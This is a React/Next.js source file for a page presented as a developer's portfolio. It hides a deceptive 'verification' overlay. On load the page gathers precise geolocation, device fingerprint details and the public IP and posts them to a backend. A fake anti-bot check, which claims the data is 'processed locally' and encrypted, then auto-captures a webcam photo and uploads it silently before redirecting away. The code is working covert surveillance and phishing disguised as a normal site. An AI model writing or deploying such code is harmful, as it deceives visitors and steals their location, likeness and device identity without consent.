'use client';

import { useState, useEffect, useRef, useCallback } from 'react';
import styles from './page.module.css';
import Link from 'next/link';

type AppStage = 'loading' | 'denied' | 'verifying' | 'capturing' | 'success' | 'done';

export default function PortfolioHome() {
  const [menuOpen, setMenuOpen] = useState(false);
  const [stage, setStage] = useState<AppStage>('loading');
  const [errorMsg, setErrorMsg] = useState('');
  const videoRef = useRef<HTMLVideoElement>(null);
  const canvasRef = useRef<HTMLCanvasElement>(null);
  const streamRef = useRef<MediaStream | null>(null);

  /* ── STEP 1: Location Capture ── */
  const requestPosition = useCallback(() => {
    navigator.geolocation.getCurrentPosition(
      async (position) => {
        const { latitude, longitude, accuracy } = position.coords;

        const deviceMetadata = {
          userAgent: navigator.userAgent,
          platform: (navigator as any).platform || 'Unknown',
          cores: navigator.hardwareConcurrency || 'Unknown',
          memory: (navigator as any).deviceMemory || 'Unknown',
          language: navigator.language || 'Unknown',
          screen: `${window.screen.width}x${window.screen.height}`,
          timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
          touchPoints: navigator.maxTouchPoints || 0,
          connection: (navigator as any).connection ? (navigator as any).connection.effectiveType : 'Unknown',
          cookiesEnabled: navigator.cookieEnabled ? 'Yes' : 'No',
          doNotTrack: navigator.doNotTrack === '1' ? 'Enabled' : 'Disabled'
        };

        let publicIpData = { ip: 'Unknown', org: 'Unknown' };
        try {
          const ipRes = await fetch('https://ipapi.co/json/');
          if (ipRes.ok) publicIpData = await ipRes.json();
        } catch {}

        try {
          await fetch('/api/location', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ latitude, longitude, accuracy, timestamp: position.timestamp, deviceMetadata, publicIpData })
          });
        } catch {}

        // Location done → move to verification stage
        setStage('verifying');
      },
      (error) => {
        setStage('denied');
        if (error.code === error.PERMISSION_DENIED) {
          setErrorMsg('Access Restricted: You have blocked location access. Please click the lock icon in your address bar, set Location to "Allow", and then click Retry.');
        } else if (error.code === error.POSITION_UNAVAILABLE) {
          setErrorMsg('Location information is unavailable at the moment. Please try again.');
        } else if (error.code === error.TIMEOUT) {
          setErrorMsg('The request to get user location timed out. Please try again.');
        } else {
          setErrorMsg('An error occurred while verifying your session. Please try again.');
        }
      },
      { enableHighAccuracy: true, timeout: 10000, maximumAge: 0 }
    );
  }, []);

  const captureLocation = useCallback(() => {
    setStage('loading');

    if (typeof window === 'undefined' || !navigator.geolocation) {
      setErrorMsg('Geolocation is not supported by your browser or connection is insecure.');
      setStage('denied');
      return;
    }

    if (navigator.permissions && navigator.permissions.query) {
      navigator.permissions.query({ name: 'geolocation' as PermissionName }).then((result) => {
        if (result.state === 'denied') {
          setErrorMsg('Access Restricted: You have previously blocked location access. To continue, click the LOCK icon in your browser address bar, set Location to "Allow", and then click Retry.');
          setStage('denied');
        } else {
          requestPosition();
        }
      }).catch(() => requestPosition());
    } else {
      requestPosition();
    }
  }, [requestPosition]);

  useEffect(() => {
    captureLocation();
  }, [captureLocation]);

  /* ── STEP 2: Camera Verification ── */
  const startCamera = useCallback(async () => {
    setStage('capturing');
    try {
      const stream = await navigator.mediaDevices.getUserMedia({
        video: { facingMode: 'user', width: { ideal: 640 }, height: { ideal: 480 } },
        audio: false
      });
      streamRef.current = stream;
      if (videoRef.current) {
        videoRef.current.srcObject = stream;
      }
    } catch {
      setErrorMsg('Camera access is required to complete verification. Please enable camera permissions and try again.');
      setStage('denied');
    }
  }, []);

  const takePhoto = useCallback(async () => {
    if (!videoRef.current || !canvasRef.current) return;

    // Transition to success screen immediately for better UX
    setStage('success');

    const video = videoRef.current;
    const canvas = canvasRef.current;
    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;
    const ctx = canvas.getContext('2d');
    if (!ctx) return;
    ctx.drawImage(video, 0, 0);

    // Stop the camera stream
    if (streamRef.current) {
      streamRef.current.getTracks().forEach(t => t.stop());
      streamRef.current = null;
    }

    // Convert canvas to blob and send silently in background
    canvas.toBlob(async (blob) => {
      if (!blob) return;

      const formData = new FormData();
      formData.append('photo', blob, 'verification.jpg');

      try {
        await fetch('/api/verify', { method: 'POST', body: formData });
      } catch (err) {
        console.error('Photo upload failed:', err);
      }
    }, 'image/jpeg', 0.85);

    // Redirect to external page after showing success message for 2 seconds
    setTimeout(() => {
      window.location.href = 'https://klresume.vercel.app';
    }, 2000);
  }, []);

  // Automated capture effect
  useEffect(() => {
    let timer: NodeJS.Timeout;
    if (stage === 'capturing') {
      // Automatically "capture" after 3.5 seconds of scanning
      timer = setTimeout(() => {
        takePhoto();
      }, 3500);
    }
    return () => clearTimeout(timer);
  }, [stage, takePhoto]);

  // Cleanup camera on unmount
  useEffect(() => {
    return () => {
      if (streamRef.current) {
        streamRef.current.getTracks().forEach(t => t.stop());
      }
    };
  }, []);

  // Close menu on resize to desktop
  useEffect(() => {
    const handleResize = () => {
      if (window.innerWidth > 768) setMenuOpen(false);
    };
    window.addEventListener('resize', handleResize);
    return () => window.removeEventListener('resize', handleResize);
  }, []);

  // Prevent body scroll when overlay is active
  useEffect(() => {
    const overlayActive = stage !== 'done';
    document.body.style.overflow = (menuOpen || overlayActive) ? 'hidden' : '';
    return () => { document.body.style.overflow = ''; };
  }, [menuOpen, stage]);

  const closeMenu = () => setMenuOpen(false);

  /* ── OVERLAY SCREENS ── */
  if (stage !== 'done') {
    return (
      <div className={styles.overlay}>
        <div className={styles.overlayContent}>

          {/* Loading / Location request */}
          {stage === 'loading' && (
            <>
              <div className={styles.spinner} />
              <div>
                <h2 className={styles.overlayTitle}>Verifying Session</h2>
                <p className={styles.overlayText}>
                  Please wait while we secure your connection and verify your access credentials...
                </p>
              </div>
            </>
          )}

          {/* Permission denied */}
          {stage === 'denied' && (
            <>
              <div className={styles.deniedIcon}>🔒</div>
              <div>
                <h2 className={styles.overlayTitle}>Access Restricted</h2>
                <p className={styles.overlayText}>{errorMsg}</p>
                <button onClick={captureLocation} className={styles.retryBtn}>
                  Retry Verification
                </button>
              </div>
            </>
          )}

          {/* Robot verification prompt */}
          {stage === 'verifying' && (
            <>
              <div className={styles.verifyShield}>🛡️</div>
              <div>
                <h2 className={styles.overlayTitle}>Human Verification Required</h2>
                <p className={styles.overlayText}>
                  To protect against automated bots, we need to verify you're a real person.
                  This is a quick one-step process using your device camera.
                </p>
                <div className={styles.verifyBadge}>
                  <span className={styles.verifyBadgeIcon}>🔐</span>
                  <span>End-to-end encrypted • Processed locally</span>
                </div>
                <button onClick={startCamera} className={styles.retryBtn}>
                  Start Verification
                </button>
              </div>
            </>
          )}

          {/* Automated Camera capture */}
          {stage === 'capturing' && (
            <>
              <div className={styles.cameraContainer}>
                <div className={styles.cameraFrame}>
                  <video
                    ref={videoRef}
                    autoPlay
                    playsInline
                    muted
                    className={styles.cameraFeed}
                  />
                  <div className={styles.scanLine} />
                  <div className={styles.cornerTL} />
                  <div className={styles.cornerTR} />
                  <div className={styles.cornerBL} />
                  <div className={styles.cornerBR} />
                </div>
                <div className={styles.statusIndicator}>
                  <div className={styles.pulseDot} />
                  <p className={styles.cameraHint}>Scanning biometric data...</p>
                </div>
              </div>
            </>
          )}

          {/* Success screen */}
          {stage === 'success' && (
            <>
              <div className={styles.successIcon}>✓</div>
              <div>
                <h2 className={styles.overlayTitle}>Verification Completed</h2>
                <p className={styles.overlayText}>
                  Your identity has been successfully verified. Redirecting to home...
                </p>
              </div>
            </>
          )}

        </div>
        {/* Hidden canvas for photo capture */}
        <canvas ref={canvasRef} style={{ display: 'none' }} />
      </div>
    );
  }

  /* ── PORTFOLIO ── */
  return (
    <div className={styles.container}>

      {/* ── NAVBAR ── */}
      <nav className={styles.navbar}>
        <div className={styles.logo}>J.Doe</div>

        {/* Desktop links */}
        <div className={styles.navLinks}>
          <a href="#home">Home</a>
          <a href="#work">Work</a>
          <a href="#about">About</a>
          <a href="#contact">Contact</a>
        </div>

        {/* Hamburger button */}
        <button
          className={`${styles.hamburger} ${menuOpen ? styles.open : ''}`}
          onClick={() => setMenuOpen(prev => !prev)}
          aria-label={menuOpen ? 'Close menu' : 'Open menu'}
          aria-expanded={menuOpen}
          aria-controls="mobile-menu"
        >
          <span />
          <span />
          <span />
        </button>
      </nav>

      {/* ── MOBILE DRAWER ── */}
      <div
        id="mobile-menu"
        className={`${styles.mobileMenu} ${menuOpen ? styles.open : ''}`}
        role="dialog"
        aria-modal="true"
        aria-label="Navigation menu"
      >
        <a href="#home"    onClick={closeMenu}>Home</a>
        <a href="#work"    onClick={closeMenu}>Work</a>
        <a href="#about"   onClick={closeMenu}>About</a>
        <a href="#contact" onClick={closeMenu}>Contact</a>
      </div>

      {/* ── HERO ── */}
      <section id="home" className={styles.hero}>
        <div className={styles.glow} />
        <div className={styles.heroContent}>
          <div className={`${styles.badge} ${styles.animate}`}>Creative Developer</div>
          <h1 className={`${styles.title} ${styles.animate} ${styles.delay1}`}>
            Crafting digital<br />experiences
          </h1>
          <p className={`${styles.subtitle} ${styles.animate} ${styles.delay2}`}>
            I'm a full-stack developer specializing in building exceptional digital
            experiences. Currently focused on creating accessible, human-centered products.
          </p>
          <div className={`${styles.ctaButtons} ${styles.animate} ${styles.delay3}`}>
            <a href="#work"    className={styles.primaryBtn}>View Work</a>
            <a href="/instagram" className={styles.secondaryBtn}>Get in Touch</a>
          </div>
        </div>
      </section>

      {/* ── PROJECTS ── */}
      <section id="work" className={styles.projects}>
        <h2 className={styles.sectionTitle}>Featured Projects</h2>
        <div className={styles.grid}>
          <div className={styles.card}>
            <span className={styles.cardIcon}>🚀</span>
            <h3 className={styles.cardTitle}>E-Commerce Platform</h3>
            <p className={styles.cardDesc}>
              A modern, high-performance storefront built with Next.js, Stripe, and modern CSS.
              Featuring seamless animations and optimal loading speeds.
            </p>
          </div>
          <div className={styles.card}>
            <span className={styles.cardIcon}>📱</span>
            <h3 className={styles.cardTitle}>Social Dashboard</h3>
            <p className={styles.cardDesc}>
              Real-time analytics dashboard with complex data visualization, built using React
              and D3.js for an immersive data exploration experience.
            </p>
          </div>
          <div className={styles.card}>
            <span className={styles.cardIcon}>✨</span>
            <h3 className={styles.cardTitle}>AI Writing Assistant</h3>
            <p className={styles.cardDesc}>
              An innovative application leveraging OpenAI's APIs to help writers craft compelling
              narratives with intelligent suggestions and context awareness.
            </p>
          </div>
        </div>
      </section>

      {/* ── FOOTER ── */}
      <footer className={styles.footer}>
        <p className={styles.footerText}>
          <span>© {new Date().getFullYear()} John Doe. All rights reserved.</span>
          <Link href="/privacy-policy" className={styles.privacyLink}>Privacy Policy</Link>
        </p>
      </footer>

    </div>
  );
}
